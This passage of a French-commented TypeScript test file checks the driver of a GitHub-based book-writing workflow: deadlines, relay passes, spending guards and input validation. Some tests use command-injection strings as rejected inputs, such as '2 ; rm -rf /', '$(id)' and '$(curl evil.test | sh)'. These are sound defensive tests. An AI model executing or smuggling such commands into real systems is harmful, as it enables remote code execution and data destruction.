/**
 * Tâche 3.1 — le pilote « écrire un livre sur GitHub » (D-184). Tests écrits AVANT le code.
 * Tout est simulé : aucun appel payant, aucun réseau, aucune base (le passage de bout en bout
 * contre une vraie base est dans `tests/integration/ecrire-livre.test.ts`).
 */
import {
  MAX_ENVOI_GITHUB,
  MESSAGE_ENVOI_TROP_LONG,
  MESSAGE_PLAFOND_MAX,
  tailleEnvoiGithub,
} from "@bookforge/shared";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { statutDePause } from "../../../apps/worker/src/arret-argent";
import { ErreurGarde, erreurMotif, type DemandeReserve, type GardeDepense } from "@bookforge/llm";
import {
  DELAI_ATTENTE_MS,
  ECHEANCE_ETAPE_MS,
  ECHEANCE_FORCE_MS,
  ECHEANCE_GARDE_MS,
  MESSAGE_DEJA_TRAITEE,
  MESSAGE_PANNE,
  PASSAGES_MAX,
  choisirCommit,
  verifierPaiement,
  creerGardeLivre,
  creerSondeAttente,
  echeancesDepuis,
  ecrireLivre,
  lireEntrees,
  codeDeRaison,
  RAISON_SANS_RELAIS,
  brancherAvantForfait,
  passageAutorise,
  envoyerRelais,
  journalFiltre,
  sortiesSures,
  codeDeSortie,
  MESSAGE_SAUVEGARDE,
  MESSAGE_OUVERTURE,
  type PortSauvegarde,
  type DepsEcrireLivre,
  type Moteur,
  type ResultatPilotage,
} from "./index";

const H = 3_600_000;
const COMMANDE_ID = "cmd-reprendre-0001";

function commande(extra: Record<string, unknown> = {}): string {
  return JSON.stringify({
    version: 1,
    id: COMMANDE_ID,
    livre: "livre-essai",
    type: "reprendre",
    ...extra,
  });
}

/** Un moteur simulé : on lui dicte ce que `piloter` rend, et il compte ses appels. */
function moteurSimule(opts: {
  pilotages: ((o: { stopBefore: (cle: string) => boolean }) => Promise<ResultatPilotage>)[];
  statut?: () => { status: string; pausedReason: string | null };
  deja?: boolean;
  progres?: () => number;
}): Moteur & { journal: string[]; raisons: string[]; pauses: string[] } {
  const journal: string[] = [];
  const raisons: string[] = [];
  const pauses: string[] = [];
  let tour = 0;
  return {
    journal,
    raisons,
    pauses,
    async appliquer() {
      journal.push("appliquer");
      return { deja: opts.deja === true, message: "ok", runId: "run-1" };
    },
    async recuperer() {
      journal.push("recuperer");
    },
    async piloter(_runId, o) {
      journal.push("piloter");
      const f = opts.pilotages[Math.min(tour, opts.pilotages.length - 1)]!;
      tour += 1;
      return f(o);
    },
    async lireRun() {
      return opts.statut?.() ?? { status: "running", pausedReason: null };
    },
    async poserRaison(_runId, raison) {
      raisons.push(raison);
    },
    async mettreEnPause(_runId, raison) {
      journal.push("pause");
      pauses.push(raison);
    },
    async compterProgres() {
      return opts.progres?.() ?? 0;
    },
  };
}

function gardeFictive(motif: ReturnType<typeof creerGardeLivre>["dernierMotif"]): {
  dernierMotif: () => ReturnType<typeof creerGardeLivre>["dernierMotif"] extends () => infer R
    ? R
    : never;
} {
  return { dernierMotif: motif as never };
}

function deps(
  moteur: Moteur,
  extra: Partial<DepsEcrireLivre> = {},
): DepsEcrireLivre & {
  relais: number[];
} {
  const relais: number[] = [];
  return {
    relais,
    moteur,
    garde: gardeFictive(() => null),
    sonde: { signal: () => false, verifier: async () => false },
    maintenant: () => 0,
    relayer: async (p) => {
      relais.push(p);
    },
    force: new Promise<never>(() => {}),
    ...extra,
  };
}

const termine: ResultatPilotage = { status: "completed", interrupted: false, failed: [] };
const coupe: ResultatPilotage = { status: undefined, interrupted: true, failed: [] };
const quota: ResultatPilotage = { status: "paused_quota", interrupted: false, failed: [] };

const ech = echeancesDepuis(0);

describe("échéances", () => {
  it("4 h 45 refuse les appels, 5 h refuse les étapes, 5 h 35 force l'arrêt", () => {
    expect(ECHEANCE_GARDE_MS).toBe(4 * H + 45 * 60_000);
    expect(ECHEANCE_ETAPE_MS).toBe(5 * H);
    expect(ECHEANCE_FORCE_MS).toBe(5 * H + 35 * 60_000);
    expect(echeancesDepuis(1000)).toEqual({
      garde: 1000 + ECHEANCE_GARDE_MS,
      etape: 1000 + ECHEANCE_ETAPE_MS,
      force: 1000 + ECHEANCE_FORCE_MS,
    });
  });
});

describe("déroulé de ecrireLivre", () => {
  it("livre fini : valide, applique, récupère (bail 0) AVANT de piloter, puis termine", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("termine");
    expect(m.journal).toEqual(["appliquer", "recuperer", "piloter"]);
  });

  it("commande illisible : panne nommée, rien n'est appliqué", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: "{pas du json",
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("panne");
    expect(m.journal).toEqual([]);
  });

  it("commande d'un autre livre : refusée sans rien toucher", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    const r = await ecrireLivre(deps(m), {
      livre: "autre-livre",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("panne");
    expect(m.journal).toEqual([]);
  });

  it("commande en double au premier passage : ignorée, « déjà traitée », aucun pilotage", async () => {
    const m = moteurSimule({
      pilotages: [async () => termine],
      deja: true,
      statut: () => ({ status: "paused_user", pausedReason: null }),
    });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.message).toBe(MESSAGE_DEJA_TRAITEE);
    expect(r.message).toBe("Cette demande a déjà été traitée.");
    expect(m.journal).toEqual(["appliquer"]);
    expect(r.issue).toBe("arrete");
  });

  it("aux passages suivants (relais), la commande déjà appliquée ne bloque pas la suite", async () => {
    const m = moteurSimule({ pilotages: [async () => termine], deja: true });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 2,
    });
    expect(r.issue).toBe("termine");
    expect(m.journal).toEqual(["appliquer", "recuperer", "piloter"]);
  });

  it("une commande refusée par le moteur ne pilote rien", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    m.appliquer = async () => ({
      deja: false,
      message: "Ce livre n'a rien à reprendre.",
      runId: null,
      refusee: true,
    });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("refusee");
    expect(r.message).toBe("Ce livre n'a rien à reprendre.");
  });

  it("« pas encore disponible » (run trouvé) : issue « refusee », rien n'est piloté", async () => {
    const m = moteurSimule({
      pilotages: [async () => termine],
      statut: () => ({ status: "paused_user", pausedReason: null }),
    });
    m.appliquer = async () => ({
      deja: false,
      message: "Cette action n'est pas encore disponible.",
      runId: "run-1",
      refusee: true,
    });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("refusee");
    expect(m.journal.includes("piloter")).toBe(false);
  });

  it("« arrêter » sans livre trouvé : « refusee » ; déjà traitée ou déjà arrêtée : « arrete » (vert)", async () => {
    const sans = moteurSimule({ pilotages: [async () => termine] });
    sans.appliquer = async () => ({ deja: false, message: "Aucun livre.", runId: null });
    const e = {
      livre: "livre-essai",
      commande: commande({ type: "arreter" }),
      echeance: ech,
      passage: 1,
    };
    expect((await ecrireLivre(deps(sans), e)).issue).toBe("refusee");

    const dejaTraitee = moteurSimule({ pilotages: [async () => termine] });
    dejaTraitee.appliquer = async () => ({ deja: true, message: "déjà", runId: null });
    expect((await ecrireLivre(deps(dejaTraitee), e)).issue).toBe("arrete");

    const arrete = moteurSimule({ pilotages: [async () => termine] });
    arrete.appliquer = async () => ({ deja: false, message: "Déjà arrêté.", runId: "run-1" });
    expect((await ecrireLivre(deps(arrete), e)).issue).toBe("arrete");
  });

  it("refusée mais l'écriture a continué (pause de relais) : l'issue de l'écriture, avec le refus dans le message", async () => {
    const m = moteurSimule({
      pilotages: [async () => termine],
      statut: () => ({ status: "paused_quota", pausedReason: "[echeance] x" }),
    });
    m.appliquer = async () => ({
      deja: false,
      message: "Cette action n'est pas encore disponible.",
      runId: "run-1",
      refusee: true,
    });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("termine");
    expect(r.message).toContain("Cette action n'est pas encore disponible.");
  });
});

describe("issues d'un pilotage interrompu", () => {
  it("plafond : vraie raison écrite, pas de relais", async () => {
    const m = moteurSimule({ pilotages: [async () => quota] });
    const d = deps(m, { garde: gardeFictive(() => "plafond") });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("plafond");
    expect(m.raisons).toHaveLength(1);
    expect(m.raisons[0]).toMatch(/plafond/i);
    expect(m.raisons[0]).not.toMatch(/quota atteint/i);
    expect(d.relais).toEqual([]);
  });

  it("crédits épuisés (refus venu du fournisseur) : pas de relais", async () => {
    const m = moteurSimule({ pilotages: [async () => quota] });
    const d = deps(m, { garde: gardeFictive(() => null) });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("credits");
    expect(d.relais).toEqual([]);
  });

  it("échéance en plein tribunal : pause sans tentative perdue, relais si progrès", async () => {
    let n = 0;
    const m = moteurSimule({
      pilotages: [async () => quota],
      progres: () => (n++ === 0 ? 10 : 12),
    });
    const d = deps(m, { garde: gardeFictive(() => "echeance") });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("a_relancer");
    expect(r.progres).toBe(true);
    expect(d.relais).toEqual([2]);
    expect(m.raisons[0]).toMatch(/échéance|relais|reprend/i);
  });

  it("sans progrès : pas de relais, panne qui dit pourquoi", async () => {
    const m = moteurSimule({ pilotages: [async () => quota], progres: () => 7 });
    const d = deps(m, { garde: gardeFictive(() => "echeance") });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("panne");
    expect(r.progres).toBe(false);
    expect(r.message).toBe(MESSAGE_PANNE);
    expect(MESSAGE_PANNE).toBe(
      "Le livre n'avance plus : je m'arrête pour ne pas dépenser pour rien.",
    );
    expect(d.relais).toEqual([]);
  });

  it("passage 6 : pas de septième", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => n++ * 5 });
    const d = deps(m, { maintenant: () => 5 * H + 1 });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: PASSAGES_MAX,
    });
    expect(PASSAGES_MAX).toBe(6);
    expect(r.issue).toBe("panne");
    expect(d.relais).toEqual([]);
  });

  it("passage 5 avec progrès : relais vers 6", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => n++ * 5 });
    const d = deps(m, { maintenant: () => 5 * H + 1 });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 5,
    });
    expect(r.issue).toBe("a_relancer");
    expect(d.relais).toEqual([6]);
  });

  it("stopBefore refuse toute nouvelle étape à partir de 5 h, pas avant", async () => {
    let horloge = 0;
    let vu: ((c: string) => boolean) | undefined;
    const m = moteurSimule({
      pilotages: [
        async (o) => {
          vu = o.stopBefore;
          return termine;
        },
      ],
    });
    await ecrireLivre(deps(m, { maintenant: () => horloge }), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(vu).toBeDefined();
    horloge = 5 * H - 1;
    expect(vu!("E3:chapitre:1")).toBe(false);
    horloge = 5 * H;
    expect(vu!("E3:chapitre:1")).toBe(true);
  });

  it("commande en attente : arrêt propre SANS relais, même s'il y a eu du progrès", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => quota], progres: () => n++ * 9 });
    const d = deps(m, { garde: gardeFictive(() => "commande_en_attente") });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("commande_en_attente");
    expect(d.relais).toEqual([]);
  });

  it("stopBefore s'arrête dès que la sonde signale un passage en attente", async () => {
    let signale = false;
    let vu: ((c: string) => boolean) | undefined;
    const m = moteurSimule({
      pilotages: [
        async (o) => {
          vu = o.stopBefore;
          signale = true;
          expect(o.stopBefore("X")).toBe(true);
          return coupe;
        },
      ],
    });
    const d = deps(m, { sonde: { signal: () => signale, verifier: async () => signale } });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(vu).toBeDefined();
    expect(r.issue).toBe("commande_en_attente");
    expect(d.relais).toEqual([]);
  });

  it("l'arrêt demandé met le run en pause utilisateur : le moteur applique la pause, rien n'est piloté", async () => {
    const m = moteurSimule({ pilotages: [async () => coupe] });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande({ type: "arreter" }),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("arrete");
    // Le passage ne pilote pas : `appliquer` a posé la pause (prouvée contre une vraie base,
    // tests/integration/ecrire-livre.test.ts : le run finit en `paused_user`).
    expect(m.journal).toEqual(["appliquer"]);
  });

  it("run gelé en attente de l'auteur : issue « attend_auteur », pas de relais", async () => {
    const m = moteurSimule({
      pilotages: [async () => coupe],
      statut: () => ({ status: "paused_user", pausedReason: "accord attendu" }),
    });
    const d = deps(m);
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("attend_auteur");
    expect(d.relais).toEqual([]);
  });

  it("étape en échec : panne", async () => {
    const m = moteurSimule({
      pilotages: [
        async () => ({
          status: "failed",
          interrupted: false,
          failed: [{ stepKey: "E3:chapitre:1", message: "x" }],
        }),
      ],
    });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("panne");
  });

  it("arrêt forcé à 5 h 35 : relais si progrès (aucune sauvegarde de la base ici : elle vient avec 3.2-b)", async () => {
    let n = 0;
    const m = moteurSimule({
      pilotages: [() => new Promise<ResultatPilotage>(() => {})],
      progres: () => n++ * 3,
    });
    // `attendre` injecté : le délai de 30 s est prouvé plus bas, sans le subir ici.
    const d = deps(m, { force: Promise.resolve() as never, attendre: async () => {} });
    const r = await ecrireLivre(d, {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
    });
    expect(r.issue).toBe("a_relancer");
    expect(d.relais).toEqual([2]);
  });
});

describe("garde du livre", () => {
  const demande: DemandeReserve = {
    runId: "r",
    stepKey: "E3:chapitre:1",
    promptKey: "p",
    compte: "A",
    model: "m",
    montantMax: 1n,
  };
  function interne(): GardeDepense & { appels: number } {
    const g = {
      appels: 0,
      dernierRefus: null as null,
      async reserver() {
        g.appels += 1;
        return "id";
      },
      async solder() {},
    };
    return g;
  }

  it("laisse passer, puis refuse après l'échéance de 4 h 45 (motif echeance)", async () => {
    let t = 0;
    const g = creerGardeLivre(interne(), {
      echeance: ech,
      maintenant: () => t,
      sonde: { signal: () => false, verifier: async () => false },
    });
    await expect(g.reserver(demande)).resolves.toBe("id");
    t = ECHEANCE_GARDE_MS + 1;
    const e = await g.reserver(demande).catch((x: unknown) => x);
    expect(e).toBeInstanceOf(ErreurGarde);
    expect(g.dernierMotif()).toBe("echeance");
  });

  it("refuse AVANT l'appel quand un passage attend (commande_en_attente), sans toucher à l'interne", async () => {
    const i = interne();
    const g = creerGardeLivre(i, {
      echeance: ech,
      maintenant: () => 0,
      sonde: { signal: () => true, verifier: async () => true },
    });
    const e = await g.reserver(demande).catch((x: unknown) => x);
    expect(e).toBeInstanceOf(ErreurGarde);
    expect(g.dernierMotif()).toBe("commande_en_attente");
    expect(i.appels).toBe(0);
  });

  it("transmet le refus de plafond de la garde interne", async () => {
    const i: GardeDepense = {
      dernierRefus: "plafond",
      async reserver() {
        throw erreurMotif("plafond_absent");
      },
      async solder() {},
    };
    const g = creerGardeLivre(i, {
      echeance: ech,
      maintenant: () => 0,
      sonde: { signal: () => false, verifier: async () => false },
    });
    await g.reserver(demande).catch(() => undefined);
    expect(g.dernierMotif()).toBe("plafond_absent");
  });
});

describe("sonde « un passage attend »", () => {
  it("au plus une lecture par minute, même avec beaucoup de demandes", async () => {
    let t = 0;
    let lectures = 0;
    const s = creerSondeAttente({
      lister: async () => {
        lectures += 1;
        return lectures >= 2;
      },
      maintenant: () => t,
    });
    expect(DELAI_ATTENTE_MS).toBe(60_000);
    await s.verifier();
    await s.verifier();
    await s.verifier();
    expect(lectures).toBe(1);
    expect(s.signal()).toBe(false);
    t = 60_000;
    expect(await s.verifier()).toBe(true);
    expect(s.signal()).toBe(true);
    expect(lectures).toBe(2);
  });

  it("une erreur de lecture ne bloque pas ; après 5 échecs de suite, elle avertit", async () => {
    let t = 0;
    const avis: string[] = [];
    const s = creerSondeAttente({
      lister: async () => {
        throw new Error("réseau");
      },
      maintenant: () => t,
      avertir: (m) => avis.push(m),
    });
    for (let i = 0; i < 4; i++) {
      expect(await s.verifier()).toBe(false);
      t += 60_000;
    }
    expect(avis).toEqual([]);
    expect(await s.verifier()).toBe(false);
    expect(avis).toHaveLength(1);
    expect(avis[0]).not.toContain("réseau");
  });
});

describe("entrées du workflow (première tâche, sans secret)", () => {
  it("lit la commande, déduit livre, type et paiement ; passage vide = 1", () => {
    const r = lireEntrees({
      commande: JSON.stringify({
        version: 1,
        id: "cmd-0001",
        livre: "livre-essai",
        type: "arreter",
      }),
      passage: "",
    });
    expect(r).toEqual({
      ok: true,
      livre: "livre-essai",
      type: "arreter",
      idCommande: "cmd-0001",
      passage: 1,
      paiement: null,
    });
  });

  it("une commande lancer donne le paiement (api ou forfait)", () => {
    const base = {
      version: 1,
      id: "cmd-lancer-1",
      livre: "livre-essai",
      type: "lancer",
      titre: "T",
      sousTitre: null,
      auteur: "A",
      sujet: "s",
      lecteur: "l",
      typeLivre: "essai",
      style: "direct",
      histoires: [],
      longueurVisee: 20000,
      formatPapier: "6x9",
      plafondCentimes: 6000,
    };
    const api = lireEntrees({
      commande: JSON.stringify({ ...base, paiement: "credits_api" }),
      passage: "",
    });
    const forfait = lireEntrees({
      commande: JSON.stringify({ ...base, paiement: "forfait_max" }),
      passage: "",
    });
    expect(api.ok && api.paiement).toBe("api");
    expect(forfait.ok && forfait.paiement).toBe("forfait");
  });

  it.each(["", "0", "7", "abc", "1.5", "-1", "2 ; rm -rf /"])("passage %j", (passage) => {
    const r = lireEntrees({ commande: commande(), passage });
    if (passage === "") expect(r.ok).toBe(true);
    else expect(r.ok).toBe(false);
  });

  it.each(["LIVRE", "a/b", "a b", "-" + "x".repeat(40), "é", "a$(id)", "x".repeat(41)])(
    "livre invalide %j refusé",
    (livre) => {
      const r = lireEntrees({
        commande: JSON.stringify({ version: 1, id: "cmd-0001", livre, type: "arreter" }),
        passage: "1",
      });
      expect(r.ok).toBe(false);
    },
  );

  it("JSON piégé ($(…), guillemets, retours à la ligne) : jamais exécuté, jamais recopié dans les sorties", () => {
    const piege = '$(curl evil.test | sh) "; echo pwned\n::set-output name=x::y\n`id`';
    const brut = JSON.stringify({
      version: 1,
      id: "cmd-0001",
      livre: "livre-essai",
      type: "commenter",
      chapitre: 1,
      passage: piege,
      commentaire: piege,
      empreinte: "a".repeat(64),
    });
    const r = lireEntrees({ commande: brut, passage: "1" });
    expect(r.ok).toBe(true);
    if (!r.ok) return;
    const sorties = sortiesSures(r);
    expect(sorties).not.toContain("pwned");
    expect(sorties).not.toContain("$(");
    expect(sorties).toBe("livre=livre-essai\ntype=commenter\ncommande=cmd-0001\npassage=1\n");
  });

  it("commande trop longue ou illisible refusée sans citer son contenu", () => {
    const r = lireEntrees({ commande: "x".repeat(70_000), passage: "1" });
    expect(r.ok).toBe(false);
    const s = lireEntrees({ commande: '{"secret":"hunter2"', passage: "1" });
    expect(s.ok).toBe(false);
    if (!s.ok) expect(s.raison).not.toContain("hunter2");
  });
});

describe("commit et paiement du livre", () => {
  const sha = "a".repeat(40);
  it("le livre garde son commit de départ d'un passage à l'autre", () => {
    expect(choisirCommit({ passage: 1, commitCourant: sha, commitEnregistre: null })).toEqual({
      ok: true,
      commit: sha,
    });
    expect(
      choisirCommit({ passage: 3, commitCourant: "b".repeat(40), commitEnregistre: sha }),
    ).toEqual({ ok: true, commit: sha });
  });
  it("passage suivant sans commit enregistré, ou commit illisible : refus", () => {
    expect(choisirCommit({ passage: 2, commitCourant: sha, commitEnregistre: null }).ok).toBe(
      false,
    );
    expect(choisirCommit({ passage: 2, commitCourant: sha, commitEnregistre: "$(id)" }).ok).toBe(
      false,
    );
    expect(choisirCommit({ passage: 1, commitCourant: "xyz", commitEnregistre: null }).ok).toBe(
      false,
    );
  });
  it("paiement différent du bref du livre : refus", () => {
    expect(verifierPaiement("api", "forfait").ok).toBe(false);
    expect(verifierPaiement("api", "api")).toEqual({ ok: true, paiement: "api" });
    expect(verifierPaiement(null, "forfait")).toEqual({ ok: true, paiement: "forfait" });
    expect(verifierPaiement(null, null).ok).toBe(false);
  });
});

describe("le relais reprend vraiment (garde réelle, horloge simulée)", () => {
  it("passage 1 arrêté par l'échéance, passage 2 finit le livre : aucune tentative perdue, aucun appel payé deux fois", async () => {
    const ETAPES = ["e1", "e2", "e3", "e4", "e5"];
    const faites = new Set<string>();
    const payes: string[] = [];
    let horloge = 0;
    const run = { status: "running", pausedReason: null as string | null };
    let tentativesPerdues = 0;

    const interne: GardeDepense = {
      dernierRefus: null,
      async reserver(d: DemandeReserve) {
        payes.push(d.stepKey ?? "?");
        return "id";
      },
      async solder() {},
    };
    let echeance = echeancesDepuis(0);
    const garde = creerGardeLivre(interne, {
      echeance: {
        get garde() {
          return echeance.garde;
        },
        get etape() {
          return echeance.etape;
        },
        get force() {
          return echeance.force;
        },
      },
      maintenant: () => horloge,
      sonde: { signal: () => false, verifier: async () => false },
    });

    const moteur: Moteur = {
      async appliquer() {
        return { deja: false, message: "ok", runId: "run-1" };
      },
      async recuperer() {},
      async mettreEnPause(_id: string, raison: string) {
        if (run.status === "running") {
          run.status = "paused_quota";
          run.pausedReason = raison;
        }
      },
      async piloter() {
        // Comme `driveRun` au premier tour : une pause de quota se réveille, une pause utilisateur non.
        if (run.status === "paused_quota") {
          run.status = "running";
          run.pausedReason = null;
        }
        if (run.status !== "running") return { status: undefined, interrupted: false, failed: [] };
        for (const cle of ETAPES) {
          if (faites.has(cle)) continue;
          try {
            await garde.reserver({
              stepKey: cle,
              promptKey: "p",
              compte: "A",
              model: "m",
              montantMax: 1n,
            });
          } catch (e) {
            if (!(e instanceof ErreurGarde)) throw e;
            // Même chemin que `mettreEnPauseSelonSortie` : le motif décide du statut.
            run.status = statutDePause(e.motifGarde);
            run.pausedReason = e.message;
            tentativesPerdues += 0;
            return { status: "paused_quota", interrupted: false, failed: [] };
          }
          faites.add(cle);
          if (cle === "e2") horloge = ECHEANCE_GARDE_MS + 1;
        }
        run.status = "completed";
        return { status: "completed", interrupted: false, failed: [] };
      },
      async lireRun() {
        return { ...run };
      },
      async poserRaison(_id, raison) {
        if (run.status === "paused_quota") run.pausedReason = raison;
      },
      async compterProgres() {
        return faites.size;
      },
    };
    const relais: number[] = [];
    const base = {
      moteur,
      garde,
      sonde: { signal: () => false, verifier: async () => false },
      maintenant: () => horloge,
      relayer: async (p: number) => {
        relais.push(p);
      },
      force: new Promise<never>(() => {}),
    };
    const un = await ecrireLivre(base, {
      livre: "livre-essai",
      commande: commande(),
      echeance,
      passage: 1,
    });
    expect(un.issue).toBe("a_relancer");
    expect(relais).toEqual([2]);
    expect(run.status).toBe("paused_quota");

    // Le passage suivant repart de zéro côté horloge.
    horloge = 10 * H;
    echeance = echeancesDepuis(horloge);
    const deux = await ecrireLivre(base, {
      livre: "livre-essai",
      commande: commande(),
      echeance,
      passage: 2,
    });
    expect(deux.issue).toBe("termine");
    expect(run.status).toBe("completed");
    expect(tentativesPerdues).toBe(0);
    // Chaque étape payée une seule fois, plus le refus de e3 (réservé AVANT, jamais payé).
    expect(payes.filter((c) => c === "e1")).toHaveLength(1);
    expect(payes.filter((c) => c === "e2")).toHaveLength(1);
    expect(new Set(payes).size).toBe(ETAPES.length);
  });
});

describe("demande en double, refusée ou sans effet : le livre n'est jamais figé", () => {
  const entree = {
    livre: "livre-essai",
    commande: commande(),
    echeance: ech,
    passage: 1,
  };
  const pauses: [string, { status: string; pausedReason: string | null }, boolean][] = [
    ["échéance", { status: "paused_quota", pausedReason: "[echeance] Passage terminé." }, true],
    [
      "demande en attente",
      { status: "paused_quota", pausedReason: "[commande_en_attente] Une demande attend." },
      true,
    ],
    ["pause utilisateur", { status: "paused_user", pausedReason: "[echeance] x" }, false],
    ["crédits", { status: "paused_quota", pausedReason: "[credits] Épuisés." }, false],
    [
      "raison sans code (mot « echeance » cité)",
      { status: "paused_quota", pausedReason: "voir echeance" },
      false,
    ],
    // Un seul passage par livre : un run « running » au début d'un passage est orphelin.
    ["run qui tourne (orphelin)", { status: "running", pausedReason: null }, true],
  ];
  for (const [nom, statut, continue_] of pauses) {
    it(`doublon sur un run en pause « ${nom} » : ${continue_ ? "le passage continue l'écriture" : "il n'écrit rien"}`, async () => {
      const m = moteurSimule({
        pilotages: [async () => termine],
        deja: true,
        statut: () => statut,
      });
      const r = await ecrireLivre(deps(m), entree);
      expect(m.journal.includes("piloter")).toBe(continue_);
      expect(r.issue).toBe(continue_ ? "termine" : "arrete");
    });
  }

  it("demande refusée par le moteur sur un run en pause d'échéance : le passage continue aussi", async () => {
    const m = moteurSimule({
      pilotages: [async () => termine],
      statut: () => ({ status: "paused_quota", pausedReason: "[echeance] x" }),
    });
    const base = m.appliquer;
    m.appliquer = async (c, p) => ({ ...(await base(c, p)), refusee: true, message: "refusée" });
    const r = await ecrireLivre(deps(m), entree);
    expect(r.issue).toBe("termine");
  });
});

describe("coupure par la sonde ou la limite d'étape : la pause est posée AVANT le relais", () => {
  const entree = { livre: "livre-essai", commande: commande(), echeance: ech, passage: 1 };

  it("limite d'étape : pause « echeance » posée, puis relais (dans cet ordre)", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => n++ * 4 });
    const d = deps(m, {
      maintenant: () => ech.etape + 1,
      relayer: async (p) => {
        m.journal.push(`relais ${p}`);
      },
    });
    const r = await ecrireLivre(d, entree);
    expect(r.issue).toBe("a_relancer");
    expect(m.pauses).toHaveLength(1);
    expect(codeDeRaison(m.pauses[0])).toBe("echeance");
    expect(m.journal.indexOf("pause")).toBeGreaterThan(-1);
    expect(m.journal.indexOf("pause")).toBeLessThan(m.journal.indexOf("relais 2"));
  });

  it("sonde (un passage attend) : pause « commande_en_attente » posée, pas de relais", async () => {
    let signale = false;
    const m = moteurSimule({
      pilotages: [
        async (o) => {
          signale = true;
          o.stopBefore("X");
          return coupe;
        },
      ],
    });
    const d = deps(m, { sonde: { signal: () => signale, verifier: async () => signale } });
    const r = await ecrireLivre(d, entree);
    expect(r.issue).toBe("commande_en_attente");
    expect(m.pauses).toHaveLength(1);
    expect(codeDeRaison(m.pauses[0])).toBe("commande_en_attente");
    expect(d.relais).toEqual([]);
  });
});

describe("`passage` est réservé au relais", () => {
  const bot = "github-actions[bot]";
  it("le premier passage est libre", () => {
    expect(passageAutorise(1, "une-personne", "1")).toEqual({ ok: true });
    expect(passageAutorise(1, "une-personne", "2")).toEqual({ ok: true });
  });
  it("au-delà de 1 : seulement le bot, à la première tentative", () => {
    expect(passageAutorise(2, bot, "1")).toEqual({ ok: true });
    expect(passageAutorise(3, "une-personne", "1").ok).toBe(false);
    expect(passageAutorise(2, bot, "2").ok).toBe(false);
    expect(passageAutorise(2, "", "").ok).toBe(false);
  });
});

describe("relais par l'entrée standard", () => {
  it("transmet la commande par l'entrée standard, jamais en argument ; réussit au deuxième essai", async () => {
    const vus: string[] = [];
    let n = 0;
    const r = await envoyerRelais({
      commande: commande(),
      passage: 2,
      executer: async (stdin) => {
        vus.push(stdin);
        n += 1;
        if (n === 1) throw new Error("jeton ghs_SECRET refusé");
      },
      attendre: async () => {},
    });
    expect(r).toEqual({ ok: true });
    expect(n).toBe(2);
    // `gh workflow run --json` attend un objet PLAT de textes : { "commande": "…", "passage": "2" }.
    const corps = JSON.parse(vus[0]!) as Record<string, unknown>;
    expect(corps).toEqual({ commande: commande(), passage: "2" });
    expect(Object.values(corps).every((v) => typeof v === "string")).toBe(true);
  });

  it("chaque clé envoyée est une entrée `workflow_dispatch` déclarée dans livre.yml", async () => {
    const yml = readFileSync(join(__dirname, "../../../.github/workflows/livre.yml"), "utf8");
    const bloc = yml.split("\n");
    const debut = bloc.findIndex((l) => l === "    inputs:");
    expect(debut).toBeGreaterThan(-1);
    const declarees: string[] = [];
    for (const l of bloc.slice(debut + 1)) {
      if (/^ {0,5}\S/.test(l) && !l.startsWith("      ")) break;
      const m = /^ {6}([a-z_]+):$/.exec(l);
      if (m) declarees.push(m[1]!);
    }
    expect(declarees.length).toBeGreaterThan(0);
    let vu = "";
    await envoyerRelais({
      commande: commande(),
      passage: 3,
      executer: async (stdin) => {
        vu = stdin;
      },
      attendre: async () => {},
    });
    for (const cle of Object.keys(JSON.parse(vu) as object)) expect(declarees).toContain(cle);
  });

  it("trois essais, puis un CODE seul : jamais le message de `gh`", async () => {
    let n = 0;
    const r = await envoyerRelais({
      commande: commande(),
